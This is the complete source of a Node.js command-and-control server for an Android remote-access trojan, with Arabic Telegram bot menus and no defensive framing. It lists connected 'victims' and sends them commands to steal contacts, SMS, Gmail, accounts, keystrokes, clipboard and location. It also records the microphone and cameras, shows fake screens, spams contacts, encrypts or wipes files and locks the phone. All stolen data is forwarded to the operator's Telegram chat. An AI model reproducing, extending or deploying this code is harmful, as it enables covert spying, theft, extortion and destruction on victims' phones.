// ============================================================
// BLACK RAT SERVER v2.0 — EXPANDED FEATURE SET
// Features: contacts, call logs, mic, camera, SMS, files,
// location, photos, audio, messages, accounts, keylogger,
// notifications, screenshot, call, encrypt, wipe, lock, URL
// ============================================================

const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const TelegramBot = require('node-telegram-bot-api');
const https = require('https');
const multer = require('multer');
const fs = require('fs');
const crypto = require('crypto');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server);
const uploader = multer({ storage: multer.memoryStorage() });

// Load config
const data = JSON.parse(fs.readFileSync('./data.json', 'utf8'));
const bot = new TelegramBot(data.token, { polling: true });

const appData = new Map(); // socket.id -> device info
const victims = new Map(); // victimId -> socket

// ============================================================
// CONSTANTS & ACTIONS
// ============================================================

const ACTIONS = {
    // Existing
    GET_CONTACTS: 'get-contacts',
    GET_CALLS: 'get-calls',
    RECORD_MIC: 'record-mic',
    TAKE_SELFIE: 'take-selfie',
    TAKE_VIDEO: 'take-video',
    GET_SMS: 'get-sms',
    GET_FILES: 'get-files',
    DOWNLOAD_FILE: 'download-file',
    DELETE_FILE: 'delete-file',
    GET_LOCATION: 'get-location',
    GET_PHOTOS: 'get-photos',
    PLAY_AUDIO: 'play-audio',
    STOP_AUDIO: 'stop-audio',
    SEND_SMS: 'send-sms',
    GET_ACCOUNTS: 'get-accounts',
    KEYLOGGER: 'keylogger',
    GET_NOTIFICATIONS: 'get-notifications',
    SCREENSHOT: 'screenshot',
    MAKE_CALL: 'make-call',
    ENCRYPT_FILES: 'encrypt-files',
    WIPE_PHONE: 'wipe-phone',
    READ_CLIPBOARD: 'read-clipboard',
    LOCK_PHONE: 'lock-phone',
    OPEN_URL: 'open-url',
    // New additions
    GET_GMAIL: 'get-gmail',
    GET_ALL_EMAILS: 'get-all-emails',
    SMS_TO_ALL: 'sms-to-all',
    TEXT_TO_ALL: 'text-to-all',
    VIBRATE: 'vibrate',
    TOAST: 'toast',
    POP_NOTIFICATION: 'pop-notification',
    FAKE_SCREEN: 'fake-screen',
    FILE_EXPLORER: 'file-explorer',
    UPLOAD_FILE: 'upload-file',
    SELFIE_CAM: 'selfie-cam',
    MAIN_CAM: 'main-cam',
    RECORD_VOICE: 'record-voice',
    BACK: 'back'
};

// ============================================================
// HELPERS
// ============================================================

const log = (msg) => console.log(`[${new Date().toISOString()}] ${msg}`);

const sendToVictim = (victimId, action, payload = {}) => {
    const socket = victims.get(victimId);
    if (socket) {
        socket.emit('command', { action, ...payload });
        return true;
    }
    return false;
};

const sendToAll = (action, payload = {}) => {
    io.emit('command', { action, ...payload });
};

const notifyBot = (text, options = {}) => {
    bot.sendMessage(data.id, text, { parse_mode: 'HTML', ...options });
};

const buildKeyboard = (buttons) => ({
    reply_markup: {
        inline_keyboard: buttons
    }
});

// ============================================================
// DEVICE MANAGEMENT
// ============================================================

io.on('connection', (socket) => {
    const victimId = socket.handshake.query['victim-id'] || `VICTIM_${Date.now()}`;
    const deviceModel = socket.handshake.query['model'] || 'Unknown';
    const deviceIp = socket.handshake.query['ip'] || socket.handshake.address;
    const androidVersion = socket.handshake.query['android'] || 'Unknown';

    victims.set(victimId, socket);
    appData.set(socket.id, { victimId, deviceModel, deviceIp, androidVersion, connectedAt: new Date() });

    log(`[+] Device connected: ${victimId} | ${deviceModel} | ${deviceIp}`);

    // Notify bot
    notifyBot(
        `<b>✯ جهاز جديد متصل</b>\n\n` +
        `<b>الاسم:</b> ${victimId}\n` +
        `<b>الموديل:</b> ${deviceModel}\n` +
        `<b>الإصدار:</b> Android ${androidVersion}\n` +
        `<b>IP:</b> ${deviceIp}\n` +
        `<b>الوقت:</b> ${new Date().toLocaleString()}`,
        buildKeyboard([
            [{ text: '📱 فتح قائمة التحكم', callback_data: `menu_${victimId}` }]
        ])
    );

    // Handle incoming data from victim
    socket.on('response', (res) => handleVictimResponse(victimId, res));

    socket.on('disconnect', () => {
        victims.delete(victimId);
        appData.delete(socket.id);
        log(`[-] Device disconnected: ${victimId}`);
        notifyBot(
            `<b>✯ جهاز منقطع</b>\n\n` +
            `<b>الاسم:</b> ${victimId}\n` +
            `<b>الموديل:</b> ${deviceModel}\n` +
            `<b>IP:</b> ${deviceIp}`
        );
    });
});

// ============================================================
// RESPONSE HANDLER
// ============================================================

function handleVictimResponse(victimId, res) {
    const { type, payload } = res;
    log(`[RESPONSE] ${victimId} -> ${type}`);

    switch (type) {
        case 'contacts':
            sendContactsList(victimId, payload);
            break;
        case 'calls':
            sendCallLogs(victimId, payload);
            break;
        case 'sms':
            sendSMSList(victimId, payload);
            break;
        case 'photos':
            sendPhotos(victimId, payload);
            break;
        case 'files':
            sendFileList(victimId, payload);
            break;
        case 'location':
            sendLocation(victimId, payload);
            break;
        case 'accounts':
            sendAccounts(victimId, payload);
            break;
        case 'notifications':
            sendNotifications(victimId, payload);
            break;
        case 'clipboard':
            sendClipboard(victimId, payload);
            break;
        case 'keylogger':
            sendKeylogs(victimId, payload);
            break;
        case 'screenshot':
        case 'selfie':
        case 'video':
            sendMedia(victimId, type, payload);
            break;
        case 'audio':
            sendAudio(victimId, payload);
            break;
        case 'file_download':
            sendFileToBot(victimId, payload);
            break;
        case 'gmail':
            sendGmail(victimId, payload);
            break;
        case 'status':
            notifyBot(`<b>✯ حالة العملية</b>\n\n<code>${payload.message}</code>`);
            break;
        default:
            log(`[UNKNOWN] ${type}`);
    }
}

// ============================================================
// DATA SENDERS
// ============================================================

function sendContactsList(victimId, contacts) {
    if (!contacts || contacts.length === 0) {
        notifyBot(`<b>✯ لا يوجد جهات اتصال</b>`);
        return;
    }
    let text = `<b>✯ جهات اتصال ${victimId}</b>\n\n`;
    contacts.slice(0, 50).forEach((c, i) => {
        text += `${i + 1}. ${c.name || 'بدون اسم'}\n   📞 ${c.phone}\n\n`;
    });
    if (contacts.length > 50) text += `\n... و ${contacts.length - 50} جهة أخرى`;
    notifyBot(text);
}

function sendCallLogs(victimId, calls) {
    if (!calls || calls.length === 0) {
        notifyBot(`<b>✯ لا يوجد سجل مكالمات</b>`);
        return;
    }
    let text = `<b>✯ سجل المكالمات ${victimId}</b>\n\n`;
    calls.slice(0, 30).forEach((c, i) => {
        const icon = c.type === 'incoming' ? '📥' : c.type === 'outgoing' ? '📤' : '❌';
        text += `${icon} ${c.number}\n   ⏱ ${c.duration}s | 📅 ${c.date}\n\n`;
    });
    notifyBot(text);
}

function sendSMSList(victimId, sms) {
    if (!sms || sms.length === 0) {
        notifyBot(`<b>✯ لا يوجد رسائل</b>`);
        return;
    }
    let text = `<b>✯ الرسائل ${victimId}</b>\n\n`;
    sms.slice(0, 20).forEach((s, i) => {
        text += `<b>${i + 1}. ${s.address}</b>\n${s.body.substring(0, 100)}${s.body.length > 100 ? '...' : ''}\n📅 ${s.date}\n\n`;
    });
    notifyBot(text);
}

function sendPhotos(victimId, photos) {
    if (!photos || photos.length === 0) {
        notifyBot(`<b>✯ لا توجد صور</b>`);
        return;
    }
    notifyBot(`<b>✯ تم العثور على ${photos.length} صورة</b>`);
    photos.slice(0, 5).forEach((p, i) => {
        bot.sendPhoto(data.id, p.buffer, { caption: `📸 ${victimId} - ${i + 1}` });
    });
}

function sendFileList(victimId, files) {
    if (!files || files.length === 0) {
        notifyBot(`<b>✯ لا توجد ملفات</b>`);
        return;
    }
    let text = `<b>✯ الملفات ${victimId}</b>\n\n`;
    files.slice(0, 30).forEach((f, i) => {
        const icon = f.isFolder ? '📁' : '📄';
        text += `${icon} ${f.name} (${f.size || 0}B)\n`;
    });
    notifyBot(text);
}

function sendLocation(victimId, loc) {
    if (!loc) {
        notifyBot(`<b>✯ تعذر الحصول على الموقع</b>`);
        return;
    }
    const mapsUrl = `https://maps.google.com/?q=${loc.lat},${loc.lon}`;
    notifyBot(
        `<b>✯ الموقع ${victimId}</b>\n\n` +
        `<b>خط العرض:</b> ${loc.lat}\n` +
        `<b>خط الطول:</b> ${loc.lon}\n` +
        `<b>الدقة:</b> ${loc.accuracy}m\n\n` +
        `<a href="${mapsUrl}">🗺 فتح في الخرائط</a>`
    );
    bot.sendLocation(data.id, loc.lat, loc.lon);
}

function sendAccounts(victimId, accounts) {
    if (!accounts || accounts.length === 0) {
        notifyBot(`<b>✯ لا توجد حسابات</b>`);
        return;
    }
    let text = `<b>✯ الحسابات ${victimId}</b>\n\n`;
    accounts.forEach((a, i) => {
        text += `${i + 1}. <b>${a.type}</b>\n   👤 ${a.name}\n   📧 ${a.email}\n\n`;
    });
    notifyBot(text);
}

function sendNotifications(victimId, notifs) {
    if (!notifs || notifs.length === 0) {
        notifyBot(`<b>✯ لا توجد إشعارات</b>`);
        return;
    }
    let text = `<b>✯ الإشعارات ${victimId}</b>\n\n`;
    notifs.slice(0, 20).forEach((n, i) => {
        text += `${i + 1}. <b>${n.app}</b>\n   ${n.title}\n   ${n.text}\n   📅 ${n.time}\n\n`;
    });
    notifyBot(text);
}

function sendClipboard(victimId, content) {
    notifyBot(`<b>✯ الحافظة ${victimId}</b>\n\n<code>${content || 'فارغة'}</code>`);
}

function sendKeylogs(victimId, logs) {
    if (!logs || logs.length === 0) return;
    let text = `<b>✯ سجل الكتابة ${victimId}</b>\n\n`;
    logs.forEach((l) => {
        text += `[${l.time}] ${l.app}: <code>${l.text}</code>\n`;
    });
    notifyBot(text);
}

function sendMedia(victimId, type, payload) {
    const caption = `<b>✯ ${type === 'screenshot' ? 'لقطة شاشة' : type === 'selfie' ? 'سيلفي' : 'فيديو'} ${victimId}</b>`;
    if (type === 'video') {
        bot.sendVideo(data.id, payload.buffer, { caption, parse_mode: 'HTML' });
    } else {
        bot.sendPhoto(data.id, payload.buffer, { caption, parse_mode: 'HTML' });
    }
}

function sendAudio(victimId, payload) {
    bot.sendVoice(data.id, payload.buffer, { caption: `<b>✯ تسجيل صوتي ${victimId}</b>`, parse_mode: 'HTML' });
}

function sendFileToBot(victimId, payload) {
    bot.sendDocument(data.id, payload.buffer, {
        caption: `<b>✯ ملف من ${victimId}</b>\n<code>${payload.name}</code>`,
        parse_mode: 'HTML'
    }, {
        filename: payload.name,
        contentType: 'application/octet-stream'
    });
}

function sendGmail(victimId, emails) {
    if (!emails || emails.length === 0) {
        notifyBot(`<b>✯ لا توجد رسائل جيميل</b>`);
        return;
    }
    let text = `<b>✯ رسائل جيميل ${victimId}</b>\n\n`;
    emails.slice(0, 10).forEach((e, i) => {
        text += `${i + 1}. <b>${e.subject}</b>\n   من: ${e.from}\n   ${e.snippet}\n\n`;
    });
    notifyBot(text);
}

// ============================================================
// COMMAND HANDLERS
// ============================================================

const commands = {
    [ACTIONS.GET_CONTACTS]: (victimId) => sendToVictim(victimId, 'get_contacts'),
    [ACTIONS.GET_CALLS]: (victimId) => sendToVictim(victimId, 'get_calls'),
    [ACTIONS.RECORD_MIC]: (victimId, args) => sendToVictim(victimId, 'record_mic', { duration: args[0] || 10 }),
    [ACTIONS.TAKE_SELFIE]: (victimId) => sendToVictim(victimId, 'take_selfie'),
    [ACTIONS.TAKE_VIDEO]: (victimId, args) => sendToVictim(victimId, 'take_video', { duration: args[0] || 10 }),
    [ACTIONS.GET_SMS]: (victimId) => sendToVictim(victimId, 'get_sms'),
    [ACTIONS.GET_FILES]: (victimId, args) => sendToVictim(victimId, 'get_files', { path: args[0] || '/' }),
    [ACTIONS.DOWNLOAD_FILE]: (victimId, args) => sendToVictim(victimId, 'download_file', { path: args[0] }),
    [ACTIONS.DELETE_FILE]: (victimId, args) => sendToVictim(victimId, 'delete_file', { path: args[0] }),
    [ACTIONS.GET_LOCATION]: (victimId) => sendToVictim(victimId, 'get_location'),
    [ACTIONS.GET_PHOTOS]: (victimId) => sendToVictim(victimId, 'get_photos'),
    [ACTIONS.PLAY_AUDIO]: (victimId, args) => sendToVictim(victimId, 'play_audio', { url: args[0] }),
    [ACTIONS.STOP_AUDIO]: (victimId) => sendToVictim(victimId, 'stop_audio'),
    [ACTIONS.SEND_SMS]: (victimId, args) => sendToVictim(victimId, 'send_sms', { number: args[0], text: args.slice(1).join(' ') }),
    [ACTIONS.GET_ACCOUNTS]: (victimId) => sendToVictim(victimId, 'get_accounts'),
    [ACTIONS.KEYLOGGER]: (victimId, args) => sendToVictim(victimId, 'keylogger', { enable: args[0] === 'on' }),
    [ACTIONS.GET_NOTIFICATIONS]: (victimId) => sendToVictim(victimId, 'get_notifications'),
    [ACTIONS.SCREENSHOT]: (victimId) => sendToVictim(victimId, 'screenshot'),
    [ACTIONS.MAKE_CALL]: (victimId, args) => sendToVictim(victimId, 'make_call', { number: args[0] }),
    [ACTIONS.ENCRYPT_FILES]: (victimId, args) => sendToVictim(victimId, 'encrypt_files', { path: args[0], key: args[1] }),
    [ACTIONS.WIPE_PHONE]: (victimId) => sendToVictim(victimId, 'wipe_phone'),
    [ACTIONS.READ_CLIPBOARD]: (victimId) => sendToVictim(victimId, 'read_clipboard'),
    [ACTIONS.LOCK_PHONE]: (victimId, args) => sendToVictim(victimId, 'lock_phone', { pin: args[0] }),
    [ACTIONS.OPEN_URL]: (victimId, args) => sendToVictim(victimId, 'open_url', { url: args[0] }),
    [ACTIONS.GET_GMAIL]: (victimId) => sendToVictim(victimId, 'get_gmail'),
    [ACTIONS.GET_ALL_EMAILS]: (victimId) => sendToVictim(victimId, 'get_all_emails'),
    [ACTIONS.SMS_TO_ALL]: (victimId, args) => sendToVictim(victimId, 'sms_to_all', { text: args.join(' ') }),
    [ACTIONS.TEXT_TO_ALL]: (victimId, args) => sendToVictim(victimId, 'text_to_all', { text: args.join(' ') }),
    [ACTIONS.VIBRATE]: (victimId, args) => sendToVictim(victimId, 'vibrate', { duration: args[0] || 1000 }),
    [ACTIONS.TOAST]: (victimId, args) => sendToVictim(victimId, 'toast', { text: args.join(' ') }),
    [ACTIONS.POP_NOTIFICATION]: (victimId, args) => sendToVictim(victimId, 'pop_notification', { title: args[0], text: args.slice(1).join(' ') }),
    [ACTIONS.FAKE_SCREEN]: (victimId, args) => sendToVictim(victimId, 'fake_screen', { type: args[0] }),
    [ACTIONS.FILE_EXPLORER]: (victimId, args) => sendToVictim(victimId, 'file_explorer', { path: args[0] || '/' }),
    [ACTIONS.UPLOAD_FILE]: (victimId, args) => sendToVictim(victimId, 'upload_file', { path: args[0], url: args[1] }),
    [ACTIONS.SELFIE_CAM]: (victimId) => sendToVictim(victimId, 'selfie_cam'),
    [ACTIONS.MAIN_CAM]: (victimId) => sendToVictim(victimId, 'main_cam'),
    [ACTIONS.RECORD_VOICE]: (victimId, args) => sendToVictim(victimId, 'record_voice', { duration: args[0] || 5 })
};

// ============================================================
// BOT COMMAND PROCESSOR
// ============================================================

bot.on('message', (msg) => {
    if (msg.from.id !== data.id) return;
    const text = msg.text || '';
    if (!text.startsWith('/')) return;

    const parts = text.slice(1).split(' ');
    const cmd = parts[0];
    const args = parts.slice(1);

    // Broadcast to all victims
    if (cmd === 'all') {
        const action = args[0];
        const cmdArgs = args.slice(1);
        if (commands[action]) {
            sendToAll('command', { action, args: cmdArgs });
            notifyBot(`<b>✯ تم إرسال الأمر لجميع الأجهزة</b>\n<code>${action}</code>`);
        }
        return;
    }

    // Single victim command: /victimId action args...
    const victimId = cmd;
    const action = args[0];
    const cmdArgs = args.slice(1);

    if (!victims.has(victimId)) {
        notifyBot(`<b>✯ الجهاز غير متصل</b>\n<code>${victimId}</code>`);
        return;
    }

    if (commands[action]) {
        commands[action](victimId, cmdArgs);
        notifyBot(`<b>✯ تم إرسال الأمر</b>\n<code>${action}</code> → <code>${victimId}</code>`);
    } else {
        notifyBot(`<b>✯ أمر غير معروف</b>\nالأوامر المتاحة:\n<code>${Object.keys(commands).join('\n')}</code>`);
    }
});

// ============================================================
// CALLBACK QUERY HANDLER (INLINE KEYBOARDS)
// ============================================================

bot.on('callback_query', (query) => {
    if (query.from.id !== data.id) return;
    const data_q = query.data;

    if (data_q.startsWith('menu_')) {
        const victimId = data_q.replace('menu_', '');
        showVictimMenu(victimId, query.message.message_id);
    } else if (data_q.startsWith('cmd_')) {
        const [, victimId, action, ...args] = data_q.split('_');
        if (commands[action]) {
            commands[action](victimId, args);
            bot.answerCallbackQuery(query.id, { text: `تم: ${action}` });
        }
    } else if (data_q === 'list_victims') {
        showVictimsList(query.message.message_id);
    } else if (data_q === 'back_main') {
        showMainMenu(query.message.message_id);
    }

    bot.answerCallbackQuery(query.id);
});

// ============================================================
// MENU BUILDERS
// ============================================================

function showMainMenu(messageId = null) {
    const text = `<b>✯ القائمة الرئيسية</b>\n\nاختر جهازاً للتحكم:`;
    const keyboard = [];
    for (const [victimId, socket] of victims) {
        const info = appData.get(socket.id);
        keyboard.push([{ text: `📱 ${victimId} - ${info?.deviceModel || 'Unknown'}`, callback_data: `menu_${victimId}` }]);
    }
    keyboard.push([{ text: '📋 تحديث القائمة', callback_data: 'list_victims' }]);

    if (messageId) {
        bot.editMessageText(text, { chat_id: data.id, message_id: messageId, parse_mode: 'HTML', reply_markup: { inline_keyboard: keyboard } });
    } else {
        notifyBot(text, { reply_markup: { inline_keyboard: keyboard } });
    }
}

function showVictimsList(messageId) {
    showMainMenu(messageId);
}

function showVictimMenu(victimId, messageId) {
    const text = `<b>✯ قائمة التحكم ${victimId}</b>\n\nاختر الأمر:`;
    const keyboard = [
        // Row 1
        [{ text: '📒 جهات الاتصال', callback_data: `cmd_${victimId}_${ACTIONS.GET_CONTACTS}` },
         { text: '📞 سجل المكالمات', callback_data: `cmd_${victimId}_${ACTIONS.GET_CALLS}` }],
        // Row 2
        [{ text: '🎙 تسجيل صوت', callback_data: `cmd_${victimId}_${ACTIONS.RECORD_MIC}_10` },
         { text: '📸 كاميرا أمامية', callback_data: `cmd_${victimId}_${ACTIONS.SELFIE_CAM}` }],
        // Row 3
        [{ text: '📷 كاميرا خلفية', callback_data: `cmd_${victimId}_${ACTIONS.MAIN_CAM}` },
         { text: '📽 فيديو', callback_data: `cmd_${victimId}_${ACTIONS.TAKE_VIDEO}_10` }],
        // Row 4
        [{ text: '💬 سحب الرسائل', callback_data: `cmd_${victimId}_${ACTIONS.GET_SMS}` },
         { text: '📧 سحب جيميل', callback_data: `cmd_${victimId}_${ACTIONS.GET_GMAIL}` }],
        // Row 5
        [{ text: '📂 الملفات', callback_data: `cmd_${victimId}_${ACTIONS.GET_FILES}_/` },
         { text: '🖼 الصور', callback_data: `cmd_${victimId}_${ACTIONS.GET_PHOTOS}` }],
        // Row 6
        [{ text: '📍 الموقع', callback_data: `cmd_${victimId}_${ACTIONS.GET_LOCATION}` },
         { text: '💳 الحسابات', callback_data: `cmd_${victimId}_${ACTIONS.GET_ACCOUNTS}` }],
        // Row 7
        [{ text: '📋 الحافظة', callback_data: `cmd_${victimId}_${ACTIONS.READ_CLIPBOARD}` },
         { text: '📝 keylogger', callback_data: `cmd_${victimId}_${ACTIONS.KEYLOGGER}_on` }],
        // Row 8
        [{ text: '📺 لقطة شاشة', callback_data: `cmd_${victimId}_${ACTIONS.SCREENSHOT}` },
         { text: '🦝 الإشعارات', callback_data: `cmd_${victimId}_${ACTIONS.GET_NOTIFICATIONS}` }],
        // Row 9
        [{ text: '☎️ اتصال', callback_data: `cmd_${victimId}_${ACTIONS.MAKE_CALL}` },
         { text: '🔗 فتح رابط', callback_data: `cmd_${victimId}_${ACTIONS.OPEN_URL}` }],
        // Row 10
        [{ text: '🔊 تشغيل صوت', callback_data: `cmd_${victimId}_${ACTIONS.PLAY_AUDIO}` },
         { text: '🔇 إيقاف صوت', callback_data: `cmd_${victimId}_${ACTIONS.STOP_AUDIO}` }],
        // Row 11
        [{ text: '📳 اهتزاز', callback_data: `cmd_${victimId}_${ACTIONS.VIBRATE}_1000` },
         { text: '💬 رسالة SMS', callback_data: `cmd_${victimId}_${ACTIONS.SEND_SMS}` }],
        // Row 12
        [{ text: '📧 رسالة للجميع', callback_data: `cmd_${victimId}_${ACTIONS.SMS_TO_ALL}` },
         { text: '💬 نص للجميع', callback_data: `cmd_${victimId}_${ACTIONS.TEXT_TO_ALL}` }],
        // Row 13
        [{ text: '⚠️ تشفير ملفات', callback_data: `cmd_${victimId}_${ACTIONS.ENCRYPT_FILES}` },
         { text: '💀 فرمعة الهاتف', callback_data: `cmd_${victimId}_${ACTIONS.WIPE_PHONE}` }],
        // Row 14
        [{ text: '🔒 قفل الهاتف', callback_data: `cmd_${victimId}_${ACTIONS.LOCK_PHONE}_1234` },
         { text: '‼️ إشعار وهمي', callback_data: `cmd_${victimId}_${ACTIONS.POP_NOTIFICATION}` }],
        // Row 15
        [{ text: '🎭 شاشة مزورة', callback_data: `cmd_${victimId}_${ACTIONS.FAKE_SCREEN}_update` },
         { text: '📤 رفع ملف', callback_data: `cmd_${victimId}_${ACTIONS.UPLOAD_FILE}` }],
        // Back
        [{ text: '🔙 رجوع', callback_data: 'back_main' }]
    ];

    bot.editMessageText(text, {
        chat_id: data.id,
        message_id: messageId,
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: keyboard }
    });
}

// ============================================================
// FILE UPLOAD ENDPOINT
// ============================================================

app.post('/upload', uploader.single('file'), (req, res) => {
    const fileName = req.file.originalname;
    const victimId = req.headers['victim-id'];

    bot.sendDocument(data.id, req.file.buffer, {
        caption: `<b>✯ ملف مرفوع من ${victimId || 'unknown'}</b>\n<code>${fileName}</code>`,
        parse_mode: 'HTML'
    }, {
        filename: fileName,
        contentType: 'application/octet-stream'
    });

    res.send('Done');
});

// ============================================================
// ROOT ENDPOINT
// ============================================================

app.get('/', (req, res) => {
    res.send(`
        <html>
        <head><title>Black Server</title></head>
        <body style="font-family:monospace;background:#000;color:#0f0;text-align:center;padding:50px;">
            <h1>⚡ BLACK SERVER v2.0 ⚡</h1>
            <p>Status: <span style="color:lime;">ONLINE</span></p>
            <p>Connected Devices: <b>${victims.size}</b></p>
            <hr style="border-color:#0f0;">
            <p style="color:#666;">${new Date().toISOString()}</p>
        </body>
        </html>
    `);
});

// ============================================================
// START SERVER
// ============================================================

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    log(`⚡ BLACK SERVER v2.0 running on port ${PORT}`);
    log(`👁 Monitoring ${victims.size} devices`);
    notifyBot(`<b>✯ السيرفر يعمل</b>\nالمنفذ: <code>${PORT}</code>\nالأجهزة المتصلة: <code>${victims.size}</code>`);
});

// ============================================================
// GRACEFUL SHUTDOWN
// ============================================================

process.on('SIGINT', () => {
    log('Shutting down...');
    notifyBot('<b>✯ السيرفر متوقف</b>');
    process.exit(0);
});
